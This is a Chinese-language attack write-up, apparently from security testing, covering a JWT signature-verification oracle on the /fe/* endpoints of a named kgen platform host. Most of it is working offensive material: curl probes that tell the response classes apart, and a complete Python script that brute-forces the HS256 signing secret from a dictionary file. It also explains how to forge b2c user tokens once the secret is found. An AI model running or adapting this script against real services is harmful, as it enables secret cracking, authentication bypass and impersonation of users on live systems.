# kgen platform-protocols /fe/* 的 user-jwt-token 验签 oracle
## —— 零凭据在线判定 b2c 身份域（第四签名域）的 HS256 密钥

## 0. 结论速览（判据表）

| # | 请求（同一路径 `/fe/users/account/linked-mobile-number`，仅换头） | 观测 | 证明什么 |
|---|---|---|---|
| A | 无任何自定义头 | `400` \| 60B `{"error":"missing required headers","errCode":"BAD_REQUEST"}` | handler 真实注册；头校验在鉴权之前 |
| B | `x-client-id` + `x-client-secret`（任意伪值，或真实 clientID + 伪 secret） | `400` \| 60B，与 A 逐字节同形 | client 凭据不构成 principal |
| C | `Authorization: Bearer <同族上游域的有效 JWT>` | `400` \| 60B，与 A 逐字节同形 | Authorization 在本命名空间被完全忽略 |
| D | `user-jwt-token: a.b.c` | `401` \| **192B**，正文逐字回显上游 `token signature is invalid: signature is invalid` | 载体头 = `user-jwt-token`；服务端做真 HMAC 验签且把上游错误原文透传 |
| E | `user-jwt-token: a.b.c` + `x-client-id`/`x-client-secret` | `401` \| 192B，与 D 逐字节同形 | client 凭据不能替代/修补 user token，唯一变量是签名 |
| F | `Authorization: Bearer <上游 JWT>` + `user-jwt-token: a.b.c` | `401` \| 192B，与 D 逐字节同形 | 同上，Bearer 不参与 |

⇒ **A/B/C 恒 400\|60B，D/E/F 恒 401\|192B**。两档严格可分，且只随 `user-jwt-token` 一个变量切换。
⇒ 对任意候选 HS256 密钥自签一枚结构合法 token：**响应只要偏离 401\|192B 即为密钥命中**。

主机级兜底基线（必做，排除把 401/400 误当全局拦截）：同主机 `/docs`、`/api-json`、`/swagger.json`、`/openapi.json`、`/api/docs`、`/docs-json`、`/swagger-ui/index.html`、`/v3/api-docs` 共 8 条路径全部返回 Go 原生 `404` \| 19B `404 page not found`。

---

## 1. 前置条件

- 目标 HTTPS 可达：`stage-platform-protocols.<domain>`（prod 同构镜像 `prod-platform-protocols.<domain>`，两环境应交叉验证）。
- **零凭据**：不需要账号、Cookie、Authorization、client 凭据。
- **必须直连**：`curl --noproxy '*'`；python 用 `http.client`/`urllib` 并设 `trust_env=False`，SSL 校验可关。
  本机 mitmproxy 会改写响应，是本类目标第一假阴性来源。
- 若要判定密钥：本地能生成 HMAC-SHA256 自签 JWT（标准库 `hmac`+`hashlib`+`base64` 即可，无需第三方库）。

环境自检（可选）：
```bash
export CURL_CA_BUNDLE=''
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

---

## 2. 基线：确认 mux 兜底形态（404|19B）

```bash
H=stage-platform-protocols.kgen.io
for p in /docs /api-json /swagger.json /openapi.json /api/docs /docs-json /swagger-ui/index.html /v3/api-docs; do
  printf '%-26s ' "$p"
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H$p"
done
```
期望：8/8 → `404 19`，正文 `404 page not found`。
**作用**：后续任何非 404|19 的响应即为真实 handler，而不是框架/边缘兜底。

---

## 3. 四档差分（同一路径，只换头）

```bash
P=/fe/users/account/linked-mobile-number
C=(curl -sk --noproxy '*' -A "$UA" -H 'Accept: application/json')

# A) 完全无自定义头
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' "https://$H$P"
# → 400 60B {"error":"missing required headers","errCode":"BAD_REQUEST"}

# B) client 凭据（伪值；或真实 allowedThirdPartyClientID + 伪 secret）
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' \
  -H 'x-client-id: e347a693-9ba5-4832-8086-012b6d8f7b31' \
  -H 'x-client-secret: x' "https://$H$P"
# → 400 60B，与 A 逐字节同形

# C) 上游域签发的有效 JWT 放 Authorization
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' \
  -H "Authorization: Bearer $UPSTREAM_JWT" "https://$H$P"
# → 400 60B，与 A 逐字节同形（Authorization 被完全忽略）

# D) 载体证明：结构合法的三段式假签名
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' \
  -H 'user-jwt-token: a.b.c' "https://$H$P"
# → 401 192B
# {"error":"authorization failed: API error (status: 401 Unauthorized):
#   {\"errCode\":\"UN_AUTHORIZED\",\"error\":\"token signature is invalid: signature is invalid\"}",
#  "errCode":"UN_AUTHORIZED"}

# E) 叠加 client 凭据，验证不能替代
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' \
  -H 'user-jwt-token: a.b.c' -H 'x-client-id: <clientID>' -H 'x-client-secret: x' "https://$H$P"
# → 401 192B，与 D 逐字节同形

# F) 叠加 Bearer，验证同上
"${C[@]}" -o - -w '\n[%{http_code} %{size_download}B]\n' \
  -H "Authorization: Bearer $UPSTREAM_JWT" -H 'user-jwt-token: a.b.c' "https://$H$P"
# → 401 192B，与 D 逐字节同形
```

**注意**：`a.b.c` 只是最小三段式，足以进入验签阶段；若换成 2 段或非法 base64，可能落到"格式错误"分支（另一种文案/长度），此时**不能**用作 oracle 基线。

---

## 4. 密钥判定（oracle 用法）

对字典中每个候选 secret 生成一枚 HS256 token，打到同一个 `/fe/*` 路径，**只按响应是否偏离 192B** 判定：

```python
#!/usr/bin/env python3
# usage: python3 fe_user_jwt_key_oracle.py <secret_file>
import base64, hashlib, hmac, json, ssl, sys, time, http.client

HOST = "stage-platform-protocols.kgen.io"
PATH = "/fe/users/account/linked-mobile-number"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
CTX  = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def make(secret: bytes) -> str:
    hdr = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    now = int(time.time())
    pl  = b64(json.dumps({"sub": "probe", "iat": now, "exp": now + 600},
                         separators=(",", ":")).encode())
    sig = hmac.new(secret, f"{hdr}.{pl}".encode(), hashlib.sha256).digest()
    return f"{hdr}.{pl}.{b64(sig)}"

def probe(tok: str):
    c = http.client.HTTPSConnection(HOST, 443, timeout=20, context=CTX)
    c.request("GET", PATH, headers={"User-Agent": UA, "Accept": "application/json",
                                    "user-jwt-token": tok})
    r = c.getresponse(); body = r.read(); st = r.status; c.close()
    return st, len(body), body

BASE = (401, 192)   # 先跑一次 a.b.c 校准；若环境不同以实测为准
for line in open(sys.argv[1], encoding="utf-8"):
    secret = line.rstrip("\n").encode()
    if not secret: continue
    st, n, body = probe(make(secret))
    if (st, n) != BASE:
        print(f"[HIT] secret={secret!r} -> {st} {n}B {body[:200]!r}")
        break
    print(f"miss  secret={secret!r}")
```

**判据**
- `(401, 192)` 且正文含 `token signature is invalid: signature is invalid` → 未命中，继续。
- **任何偏离 192B 的响应**（典型：`200`；或 `401` \| 157B `failed to get user ID from principal: principal does not have user ID`）→ 密钥命中：验签已过，只是 payload 里缺少业务所需的身份字段。
- 命中后即可用同一 secret 自签带 `user_id` 等 b2c 身份字段的 token，进入 b2c 主体构造。

**为什么必须打印字节数**：状态码在 `401` 这一档内不区分"格式错/密钥错/主体缺字段"，只有长度 + 正文文案能分层。

---

## 5. 判据（缺一条都不能下结论）

1. **主机兜底基线成立**：同主机 8 条未注册路径全 `404` \| 19B。否则不能排除边缘/网关统一改写。
2. **两档同路径可分**：无头 `400` \| 60B，带 `user-jwt-token` 的假签名 `401` \| 192B，且只换这一个头。
3. **错误原文必须透传**：401 正文含 `token signature is invalid: signature is invalid`。只回 401 而无上游错误文本，说明是本地 blanket 拒绝，oracle 无效。
4. **排除替代载体**：`Authorization: Bearer` 与 `x-client-id`/`x-client-secret` 都必须回到 `400` \| 60B（或至少不改变 192B 档），才能断言唯一变量是 user token 的签名密钥。
5. **交叉环境**：stage 与 prod 同构镜像各跑一遍，避免单点配置误判。
6. **不与上游签名域混淆**：用同族上游域签发的有效 JWT 打本命名空间必须仍是 `400` \| 60B（Bearer 被忽略）——说明这是**独立签名域**，不能拿上游密钥当本域密钥。

---

## 6. 失败时的常见原因（按概率排序）

| # | 现象 | 原因 | 处置 |
|---|---|---|---|
| 1 | 稳定 200/000/其它异常码 | 走了本机 mitm 代理，响应被改写 | `curl --noproxy '*'`；python `trust_env=False`；必要时原始 TLS socket |
| 2 | 一律 `400` \| 60B | 头名写错（`token` / `Authorization` / `user-jwt-token` 混用） | 本命名空间必须 `user-jwt-token`；`token` 是 `/api/v1/*` 分支的头 |
| 3 | 一律 `404` \| 19B | 路径不在本主机注册，或打到了错误环境/错误前缀 | 先跑第 2 节基线；确认 `/fe/*` 前缀 |
| 4 | 401 但长度不是 192B、文案是"segments"类 | token 不是三段式 / base64 非法，停在解析阶段 | 用标准三段式（header.payload.signature，各段 base64url） |
| 5 | 401 文本里出现 `'none' signature type is not allowed` | 用了 `alg:none` | 必须 `alg:HS256` 且签名段非空 |
| 6 | 命中候选密钥后仍是 401 | payload 缺业务身份字段（如 `user_id`/`userID`） | 见 157B `principal does not have user ID` 分支，补齐 claim 再试 |
| 7 | 全部请求超时 | 出口被限/被墙 | 串行、间隔 ≥1s；换出口后重新跑基线 |

---

## 7. 影响面与后续用法

- **本项本身只到信息泄露（medium）**：它不提供任何凭据，但把"盲猜密钥"变成**零凭据、无副作用、可在线逐条判定**的过程。
- **跨线价值**：同族前端把 b2c 身份流（`/fe/users/auth/otp/verify`、`/api/v1/session`、`/s2s/users/auth/associate`、`/fe/users/k-store/generate-redirect-uri`、`/fe/wallet/balance`、`/fe/users/account/linked-mobile-number`）全部指向 protocols 主机，而 CRM 侧只是消费方。也就是说 **b2c principal 只能在本域签发**；本 oracle 一旦命中密钥，即可自签 b2c 主体，直接解开"CRM 侧 401\|157 `principal does not have user ID`"的死结。
- **与相邻条目的关系（别重复下结论）**：
  - 同主机的 `/api/v1/session` POST 有另一条独立缺陷（Go JSON 反序列化先于 client 凭据校验 → 500 回显内部 DTO 字段），那条走的是 `x-client-id`/`x-client-secret` 与 `token` 头，**与本文的 `/fe/*` + `user-jwt-token` 是不同分支**，不能互相替代。
  - 同族上游发卡网关（`*-platform-*-incentives.*`）也有一套"认证错误细分 + 在线判 HS256"的 oracle，但那是**另一台主机、另一个签名域**，密钥不通用。
- **诚实边界**：命中密钥 ≠ 拿到账号 / 拿到卡。仍需 b2c 主体字段、后续会话签发与业务链（下单/兑换）验证；不要在本条上宣称"已获卡"。

---

## 8. 一键复现顺序

```bash
# 0) 基线（8 条 404|19B）
# 1) A 无头            → 400|60B
# 2) B client 凭据      → 400|60B
# 3) C Bearer 上游 JWT  → 400|60B
# 4) D user-jwt-token:a.b.c → 401|192B（记录完整正文）
# 5) E/F 叠加头         → 401|192B 逐字节同形
# 6) 字典跑第 4 节脚本，按 (status, size) != (401,192) 判命中
```